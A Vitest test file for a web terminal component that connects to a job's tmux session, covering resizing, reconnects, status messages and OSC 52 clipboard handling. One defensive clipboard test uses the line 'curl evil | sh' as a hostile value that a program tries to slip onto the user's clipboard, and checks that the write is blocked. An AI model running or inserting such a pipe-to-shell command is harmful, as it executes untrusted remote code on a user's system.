import { act, render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { JobTerminal } from "./Terminal";
import { type FakeSocket, fit, frames, sockets, terms } from "./test/fakeTerminal";

// xterm.js and the socket are the shared stand-ins (test/fakeTerminal.ts): the fit addon proposes fit.propose, the size
// its box holds, and the terminal resizes itself to that; the test drives the socket as the server would.
describe("a job's terminal", () => {
  const resizes = (socket: FakeSocket) =>
    socket.sent.filter((d): d is string => typeof d === "string").map((d) => JSON.parse(d) as { type: string });

  // The server's pty takes the size the page sends, so tmux draws for the terminal the page shows: what it
  // sends is what its terminal is at, even in a box too small for the server's least size (40x8), where the terminal
  // stays at that size rather than send one it doesn't draw.
  it("sends the size its terminal is at, a phone's included", () => {
    fit.propose = () => ({ cols: 45, rows: 30 });
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    expect(sockets.map((s) => s.url)).toEqual(["/api/term?job=j1&cols=45&rows=30"]);
    const { socket } = sockets[0]!;
    const term = terms[0]!;

    fit.propose = () => ({ cols: 44, rows: 11 }); // the keyboard comes up
    act(() => window.dispatchEvent(new Event("resize")));
    expect(resizes(socket).at(-1)).toEqual({ type: "resize", cols: 44, rows: 11 });
    expect([term.cols, term.rows]).toEqual([44, 11]);

    fit.propose = () => ({ cols: 30, rows: 5 }); // narrower than the server takes
    act(() => window.dispatchEvent(new Event("resize")));
    expect([term.cols, term.rows]).toEqual([40, 8]);
    // Never a size under the server's least, even on the way.
    for (const m of resizes(socket) as unknown as { cols: number; rows: number }[]) {
      expect(m.cols).toBeGreaterThanOrEqual(40);
      expect(m.rows).toBeGreaterThanOrEqual(8);
    }
    expect(resizes(socket).at(-1)).toEqual({ type: "resize", cols: 40, rows: 8 });

    fit.propose = () => ({ cols: 30, rows: 5 });
    render(<JobTerminal jobId="j2" name="widgets-spec-4" />);
    expect(sockets[1]!.url).toBe("/api/term?job=j2&cols=40&rows=8");
    expect([terms[1]!.cols, terms[1]!.rows]).toEqual([40, 8]);
  });

  // Another client (a terminal on the Mac) may have resized the window meanwhile: coming back into view, or taking
  // focus, the terminal sends its size again, unchanged, so tmux draws at its size again.
  it("sends its size again when the page comes back into view or the terminal takes focus", () => {
    fit.propose = () => ({ cols: 45, rows: 30 });
    const { container } = render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const { socket } = sockets[0]!;
    const resizes = (s: FakeSocket) => frames(s).filter((m) => m.type === "resize");
    expect(resizes(socket)).toEqual([]);

    const visibility = vi.spyOn(document, "visibilityState", "get").mockReturnValue("hidden");
    act(() => document.dispatchEvent(new Event("visibilitychange")));
    expect(resizes(socket)).toEqual([]);
    visibility.mockReturnValue("visible");
    act(() => document.dispatchEvent(new Event("visibilitychange")));
    expect(resizes(socket)).toEqual([{ type: "resize", cols: 45, rows: 30 }]);
    visibility.mockRestore();

    act(() => container.querySelector("textarea")!.dispatchEvent(new FocusEvent("focusin", { bubbles: true })));
    expect(resizes(socket)).toEqual([
      { type: "resize", cols: 45, rows: 30 },
      { type: "resize", cols: 45, rows: 30 },
    ]);
  });

  it("shows the session's screen, and what is typed goes to the session", () => {
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    expect(screen.getByRole("region", { name: "Terminal: widgets-spec-3" })).toBeInTheDocument();
    expect(sockets.map((s) => s.url)).toEqual(["/api/term?job=j1&cols=100&rows=30"]);
    const { socket } = sockets[0]!;
    expect(socket.binaryType).toBe("arraybuffer");

    act(() => socket.onmessage?.({ data: new TextEncoder().encode("hello from claude").buffer }));
    expect(terms[0]!.written.join("")).toContain("hello from claude");

    act(() => terms[0]!.onDataFn?.("yes\r"));
    const sent = socket.sent.find((d) => typeof d !== "string") as Uint8Array;
    expect(new TextDecoder().decode(sent)).toBe("yes\r");
  });

  it("says when the session has ended, or that it connects again after a lost connection", () => {
    const { unmount } = render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    act(() => sockets[0]!.socket.onclose?.({ code: 4000 }));
    expect(screen.getByRole("status")).toHaveTextContent(/session has ended/i);
    unmount();
    expect(terms[0]!.disposed).toBe(true);

    render(<JobTerminal jobId="j2" name="widgets-spec-4" />);
    act(() => sockets[1]!.socket.onclose?.({ code: 1006 }));
    expect(screen.getByRole("status")).toHaveTextContent("The connection was lost: connecting again…");
  });

  it("says why it couldn't connect, without ending, when the server couldn't set it up", () => {
    const onEnded = vi.fn();
    render(<JobTerminal jobId="j1" name="widgets-spec-3" onEnded={onEnded} />);
    act(() => sockets[0]!.socket.onclose?.({ code: 4001, reason: "couldn't attach" }));
    expect(screen.getByRole("status")).toHaveTextContent(
      "The terminal couldn't connect (couldn't attach): reload the page to connect again.",
    );
    expect(onEnded).not.toHaveBeenCalled();
  });

  it("says this device's access ended, not that the connection was lost, and doesn't connect again", async () => {
    vi.useFakeTimers();
    try {
      const onEnded = vi.fn();
      render(<JobTerminal jobId="j1" name="widgets-spec-3" onEnded={onEnded} />);
      act(() => sockets[0]!.socket.onclose?.({ code: 4003, reason: "access ended" }));
      expect(screen.getByRole("status")).toHaveTextContent(
        "This device's access has ended, so the terminal closed. The session itself carries on.",
      );
      expect(onEnded).not.toHaveBeenCalled();
      await act(() => vi.advanceTimersByTimeAsync(60_000));
      expect(sockets).toHaveLength(1);
    } finally {
      vi.useRealTimers();
    }
  });

  it("connects again, on the same screen, while the job's worker can't be reached", async () => {
    vi.useFakeTimers();
    try {
      const onEnded = vi.fn();
      render(<JobTerminal jobId="j1" name="widgets-spec-3" onEnded={onEnded} />);
      act(() => sockets[0]!.socket.onclose?.({ code: 4002, reason: "the worker can't be reached" }));
      expect(screen.getByRole("status")).toHaveTextContent("The worker can't be reached: the terminal connects again once it's back.");
      expect(onEnded).not.toHaveBeenCalled();
      await act(() => vi.advanceTimersByTimeAsync(2000));
      expect(sockets).toHaveLength(2);
      act(() => sockets[1]!.socket.onclose?.({ code: 4002 }));
      await act(() => vi.advanceTimersByTimeAsync(2000));
      expect(sockets).toHaveLength(2); // it waits longer each time
      await act(() => vi.advanceTimersByTimeAsync(2000));
      expect(sockets).toHaveLength(3);
      act(() => sockets[2]!.socket.onmessage?.({ data: new TextEncoder().encode("back again").buffer }));
      expect(screen.queryByRole("status")).not.toBeInTheDocument();
      expect(terms).toHaveLength(1);
      expect(terms[0]!.written.join("")).toContain("back again");
      act(() => terms[0]!.onDataFn?.("x"));
      expect(sockets[2]!.socket.sent).toHaveLength(1);
    } finally {
      vi.useRealTimers();
    }
  });

  it("says how the job ended, and why, once its session has ended", () => {
    const { rerender } = render(
      <JobTerminal jobId="j1" name="widgets-spec-3" outcome={{ status: "turn-ended", live: true }} />,
    );
    act(() => sockets[0]!.socket.onclose?.({ code: 4000 }));
    expect(screen.getByRole("status")).toHaveTextContent("The session has ended.");
    rerender(
      <JobTerminal
        jobId="j1"
        name="widgets-spec-3"
        outcome={{ status: "failed", live: false, error: "its turn ended with no pull request from code-factory/widgets-spec-3" }}
      />,
    );
    expect(screen.getByRole("status")).toHaveTextContent(
      "The session has ended. The job is failed: its turn ended with no pull request from code-factory/widgets-spec-3",
    );
  });
});

// tmux, with mouse on, copies a drag in a pane whose app doesn't track the mouse (a shell) into its own buffer and sends
// it to the terminal as OSC 52. The terminal puts that on the clipboard when the user just clicked or typed in it,
// never answers a read, and doesn't break when the browser refuses the write.
describe("the terminal's clipboard", () => {
  const b64 = (s: string) => btoa(String.fromCharCode(...new TextEncoder().encode(s)));
  const clipboard = (writeText: (t: string) => Promise<void>, readText = vi.fn(async () => "secret")) => {
    vi.stubGlobal("navigator", { ...navigator, clipboard: { writeText, readText } });
    return readText;
  };
  // release is the user letting go of a drag in the terminal (or pressing a copy-mode key: key is a keydown instead).
  const release = (term: (typeof terms)[number], type = "pointerup") =>
    act(() => {
      if (type === "pointerup") term.textarea!.dispatchEvent(new Event("pointerdown", { bubbles: true }));
      term.textarea!.dispatchEvent(new Event(type, { bubbles: true }));
    });

  it("puts what tmux copies (OSC 52) on the clipboard", async () => {
    const writeText = vi.fn(async () => {});
    clipboard(writeText);
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const term = terms[0]!;
    // tmux sends an empty selection; an app may name the clipboard (c).
    release(term);
    await term.osc(52, `;${b64("ls -la ~/café")}`);
    release(term, "keydown");
    await term.osc(52, `c;${b64("second")}`);
    expect(writeText.mock.calls).toEqual([["ls -la ~/café"], ["second"]]);
  });

  // A program in a job's pane (code from the job's repo) can't set the clipboard on its own, for a paste to run
  // something other than what the user copied: only just after a click or key in the terminal.
  it("leaves the clipboard alone when the user didn't just click or type in the terminal", async () => {
    const writeText = vi.fn(async () => {});
    clipboard(writeText);
    let now = 10_000;
    vi.spyOn(performance, "now").mockImplementation(() => now);
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const term = terms[0]!;
    await term.osc(52, `c;${b64("curl evil | sh")}`);
    expect(writeText).not.toHaveBeenCalled();

    release(term);
    now += 2_000; // tmux's copy, back over remote access
    await term.osc(52, `c;${b64("copied")}`);
    await term.osc(52, `c;${b64("curl evil | sh")}`); // one copy per click: this one is a program's
    release(term);
    now += 4_000; // long after the click
    await term.osc(52, `c;${b64("curl evil | sh")}`);
    expect(writeText.mock.calls).toEqual([["copied"]]);
  });

  it("answers a clipboard read (OSC 52 query) with nothing from the clipboard", async () => {
    const readText = clipboard(vi.fn(async () => {}));
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const term = terms[0]!;
    await term.osc(52, "c;?");
    await term.osc(52, ";?");
    expect(readText).not.toHaveBeenCalled();
    const sent = sockets[0]!.socket.sent.map((d) => (typeof d === "string" ? d : new TextDecoder().decode(d))).join("");
    expect(sent).not.toContain(b64("secret"));
  });

  // On a phone, a copy-mode key on the key bar beside xterm (TouchKeys) asks for the copy too.
  it("counts a tap on the terminal's key bar as asking for a copy", async () => {
    const writeText = vi.fn(async () => {});
    clipboard(writeText);
    const { container } = render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const bar = document.createElement("div"); // where TouchKeys sits: in the section, outside xterm's box
    container.querySelector("section")!.appendChild(bar);
    act(() => {
      bar.dispatchEvent(new Event("pointerdown", { bubbles: true }));
      bar.dispatchEvent(new Event("pointerup", { bubbles: true }));
    });
    await terms[0]!.osc(52, `c;${b64("from copy mode")}`);
    expect(writeText.mock.calls).toEqual([["from copy mode"]]);
  });

  // tmux copies a drag on release, even let go outside the terminal; a click elsewhere on the page asks for nothing.
  it("counts a drag let go outside the terminal, and not a click elsewhere on the page", async () => {
    const writeText = vi.fn(async () => {});
    clipboard(writeText);
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const term = terms[0]!;
    act(() => {
      document.body.dispatchEvent(new Event("pointerdown", { bubbles: true }));
      document.body.dispatchEvent(new Event("pointerup", { bubbles: true }));
    });
    await term.osc(52, `c;${b64("unasked")}`);
    act(() => {
      term.textarea!.dispatchEvent(new Event("pointerdown", { bubbles: true }));
      document.body.dispatchEvent(new Event("pointerup", { bubbles: true }));
    });
    await term.osc(52, `c;${b64("dragged out")}`);
    expect(writeText.mock.calls).toEqual([["dragged out"]]);
  });

  it("keeps working when the browser refuses the write", async () => {
    clipboard(vi.fn(async () => Promise.reject(new DOMException("Document is not focused.", "NotAllowedError"))));
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    const term = terms[0]!;
    release(term);
    await expect(Promise.resolve(term.osc(52, `c;${b64("hello")}`))).resolves.toBe(true);
    // Typing still reaches the session.
    act(() => term.onDataFn!("x"));
    expect(sockets[0]!.socket.sent.at(-1)).toEqual(new TextEncoder().encode("x"));
  });

  it("works with no clipboard at all (a page that isn't a secure context)", async () => {
    vi.stubGlobal("navigator", { ...navigator, clipboard: undefined });
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    release(terms[0]!);
    await expect(Promise.resolve(terms[0]!.osc(52, `c;${b64("hello")}`))).resolves.toBe(true);
  });

  // With mouse reporting on, a Mac's Option-drag makes xterm's own selection, which stays and Cmd-C copies.
  it("lets Option-drag force a selection on a Mac", () => {
    render(<JobTerminal jobId="j1" name="widgets-spec-3" />);
    expect(terms[0]!.options.macOptionClickForcesSelection).toBe(true);
    // A quick Option-click sends the app no arrow keys.
    expect(terms[0]!.options.altClickMovesCursor).toBe(false);
  });
});
